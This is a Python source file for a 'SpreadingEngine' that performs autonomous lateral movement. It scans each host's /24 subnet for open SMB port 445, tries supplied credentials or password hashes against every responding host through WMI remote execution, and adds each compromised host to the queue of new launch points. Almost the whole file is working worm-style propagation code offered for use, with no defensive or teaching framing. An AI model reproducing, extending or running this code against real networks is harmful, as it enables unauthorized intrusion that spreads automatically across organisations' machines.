import logging
from nmap_scanner import NmapScanner
from wmi_exec import WmiExec

logger = logging.getLogger(__name__)

class SpreadingEngine:
    """
    An engine for autonomous lateral movement.
    """

    def __init__(self, initial_targets, initial_credentials):
        """
        Initializes the SpreadingEngine.

        Args:
            initial_targets (list): A list of initial targets to scan from.
            initial_credentials (list): A list of initial credentials to use.
        """
        self.targets_to_scan_from = initial_targets
        self.credentials = initial_credentials
        self.compromised_hosts = set()
        self.scanned_hosts = set()
        self.network_map = {}
        self.scanner = NmapScanner()

    def start(self):
        """
        Starts the spreading engine.
        """
        logger.info("Spreading engine started.")
        self.spread()

    def spread(self):
        """
        The main spreading loop.
        """
        while self.targets_to_scan_from:
            source_host = self.targets_to_scan_from.pop(0)
            if source_host in self.scanned_hosts:
                continue

            self.scanned_hosts.add(source_host)
            logger.info(f"Scanning from {source_host}...")
            new_targets = self.find_targets(source_host)

            for target in new_targets:
                if target not in self.compromised_hosts:
                    self.attempt_compromise(source_host, target)

    def find_targets(self, source_host):
        """
        Finds potential targets on the network.
        """
        subnet = ".".join(source_host.split('.')[:3]) + ".0/24"
        logger.info(f"Scanning for targets on {subnet}...")
        results = self.scanner.scan(subnet, arguments='-p 445 --open')
        targets = []
        if results and 'scan' in results:
            for host in results['scan']:
                if results['scan'][host].get('tcp', {}).get(445, {}).get('state') == 'open':
                    targets.append(host)
        logger.info(f"Found {len(targets)} potential targets from {source_host}.")
        return targets

    def attempt_compromise(self, source_host, target):
        """
        Attempts to compromise a single target.
        """
        for cred in self.credentials:
            username = cred.get('username')
            password = cred.get('password')
            hashes = cred.get('hashes')

            try:
                executor = WmiExec(target, username, password, hashes=hashes)
                output = executor.execute('whoami')
                if output and "SMB Error" not in output:
                    logger.info(f"Successfully compromised {target} with user {username} from {source_host}.")
                    self.compromised_hosts.add(target)
                    if source_host not in self.network_map:
                        self.network_map[source_host] = []
                    self.network_map[source_host].append(target)
                    if target not in self.scanned_hosts:
                        self.targets_to_scan_from.append(target)
                    return
            except Exception as e:
                logger.error(f"Failed to compromise {target} with user {username}: {e}")
